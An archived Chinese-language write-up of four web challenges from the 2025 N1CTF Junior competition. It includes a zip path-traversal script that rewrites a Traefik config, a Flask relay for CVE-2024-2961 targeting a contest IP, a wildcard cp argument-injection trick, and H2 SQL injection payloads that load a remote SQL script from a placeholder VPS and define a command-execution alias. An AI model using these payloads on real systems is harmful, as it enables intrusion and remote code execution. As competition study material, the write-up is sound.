---
title: 2025 N1CTF Junior
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2025/02/11/2025%20N1CTF%20Junior
published_at: '2025-02-10'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 脖子疼 2025 N1CTF Juniortraefik存在任意文件解压 这里可以解压到任意目录下，覆盖原来有的内容 这里可以覆盖他的反代配置，然后把flag路由暴露出来 这里限制了flag访问必须要是本地ip，需要伪造 可以设置yaml，中间设置一个中间件，修改所有经过的xff头
  exp如下 123456789101...
license: 版权归原作者所有
content_hash: sha256:2888bc793a9ff0edf77250d2141998a0d973571acd0473707562b758998ddc53
---

> **原文标题**：2025 N1CTF Junior
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2025/02/11/2025%20N1CTF%20Junior>
> **发布日期**：2025-02-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 脖子疼

## traefik

存在任意文件解压

![image-20250209142407227](./images/01.webp)

这里可以解压到任意目录下，覆盖原来有的内容

这里可以覆盖他的反代配置，然后把flag路由暴露出来

![image-20250209142520584](./images/02.webp)

这里限制了flag访问必须要是本地ip，需要伪造

可以设置yaml，中间设置一个中间件，修改所有经过的xff头

exp如下

```python
import zipfile

if __name__ == "__main__":
    try:
        binary = '''
# Dynamic configuration

http:
  middlewares:
    set-x-forwarded-for:
      headers:
        customRequestHeaders:
          X-Forwarded-For: "127.0.0.1"
        customResponseHeaders:
          X-Real-IP: "127.0.0.1"

  services:
    proxy:
      loadBalancer:
        servers:
          - url: "http://127.0.0.1:8080"

  routers:
    index:
      rule: Path(`/public/index`)
      entrypoints: [web]
      service: proxy
      middlewares:
        - set-x-forwarded-for
    upload:
      rule: Path(`/public/upload`)
      entrypoints: [web]
      service: proxy
      middlewares:
        - set-x-forwarded-for
    flag:
      rule: Path(`/flag`)
      entrypoints: [web]
      service: proxy
      middlewares:
        - set-x-forwarded-for

'''
        zipFile = zipfile.ZipFile("test4.zip", "a", zipfile.ZIP_DEFLATED)
        info = zipfile.ZipInfo("test4.zip")
        zipFile.writestr("../../../../../../app/.config/dynamic.yml", binary)
        zipFile.close()
    except IOError as e:
        raise e
```

访问flag即可

![image-20250209142717502](./images/03.webp)

## Gavatar

```
哈哈 我是铸币，忘记cookie了
```

![image-20250209162854545](./images/04.webp)

这里file_get_contents 接受一个url，然后可以读文件

但是flag无权限，需要/readflag 才可以得到

考虑CVE-2024-2961

本地用flask起一个转接口即可

```python
import flask
import requests

app = flask.Flask(__name__)

url1 = "http://39.106.16.204:55567/avatar.php?user=test"
url2 = "http://39.106.16.204:55567/upload.php"

@app.route('/', methods=['POST'])
def hello_world():
    print(flask.request.form)
    if 'file' not in flask.request.form:
        return "No file "
    data = flask.request.form['file']
    print(data)
    files = {'url': data}
    cookies = {'PHPSESSID': '26176833c09b30e0184bdffe9a531ca5'}
    req1 = requests.post(url2, data=files,cookies=cookies)
    print(req1.text)
    req2 = requests.get(url1)
    return "File contents: "+req2.text

app.run(host='0.0.0.0', port=7999)
```

![image-20250209163039383](./images/05.webp)

得到flag

![image-20250209163051370](./images/06.webp)

## backup

f12 给了一句话后门 弹shell出来就行

![image-20250209201322497](./images/07.webp)

根目录下存在一个backup.sh

![image-20250209201503321](./images/08.webp)

第一眼尝试了软连接，但是显然不行

![image-20250209201528378](./images/09.webp)

只能修改软连接的

然后就开始了痛苦的思考。。

![74c7f0a61104e49dd871dedd51a44c8](./images/10.webp)

偶然发现

```
cp -P * /var/www/html/backup/
```

能不能控制* 为一个文件名字？

好的还是失败了

然后又想到

能不能-R指向/flag，然后-R 直接chmod flag?

失败了，本地都不行

![image-20250209202042711](./images/11.webp)

突然发现，*可以匹配文件名字，如果文件名字里面存在参数就可以添加到cp的参数里面

然后发现了这样一个参数 -H

![image-20250209202221403](./images/12.webp)

可以创建一个文件叫-H 然后创建一个软连接指向flag，这样-H 参数会覆盖掉前面的-p 完成修改权限

![image-20250209202330392](./images/13.webp)

然后cat z即可

![image-20250209202401816](./images/14.webp)

## EasyDB

这不好笑

存在sql注入

![image-20250210100658566](./images/15.webp)

使用的是h2数据库

![image-20250210101629535](./images/16.webp)

参考

[从sw历史漏洞学习h2db注入利用 - FreeBuf网络安全行业门户](https://www.freebuf.com/news/326522.html)

尝试写文件

```
admin' union select 1,file_write(hextoraw('0061'),'test'),'3'--
```

这里的file被过滤了，没有办法写入

![image-20250210102322215](./images/17.webp)

```
欸我真是傻逼，我忘记过滤了，研究了一晚上为什么我写入文件失败，本地能写doceker不行，原来是没看waf
```

### link_schema

![image-20250210105221578](./images/18.webp)

```
SELECT * FROM LINK_SCHEMA('TEST2', '', 'jdbc:h2:./test2', 'sa', 'sa', 'PUBLIC');
```

可以使用这个加载数据库

发现有一个参数INIT

```
INIT  H2 在数据库初始化时，自动执行指定的 SQL 脚本。
```

可以加载远程的sql，相当于可以执行任意sql语句

```
CREATE ALIAS SHELL AS 'String exec(String cmd) throws java.io.IOException { return new java.util.Scanner(Runtime.getRuntime().exec(cmd).getInputStream()).useDelimiter("\\A").next(); }';
CALL SHELL('touch /tmp/1');
```

语句如下

```
admin' union select 1,'2','3' from link_schema('TEST2', '', 'jdbc:h2:mem:testdb1;INIT=RUNSCRIPT FROM ''http://vps:port/hello.sql''', 'sa', 'sa', 'PUBLIC')--
```

但是RUNSCRIPT被过滤了，拼接绕过下

```
admin' union select 1,'2','3' from link_schema('TEST2', '', 'jdbc:h2:mem:testdb1;INIT=RUNSC'||'RIPT FROM ''http://vps:port/hello.sql''', 'sa', 'sa', 'PUBLIC')--
```

![image-20250210111020988](./images/19.webp)
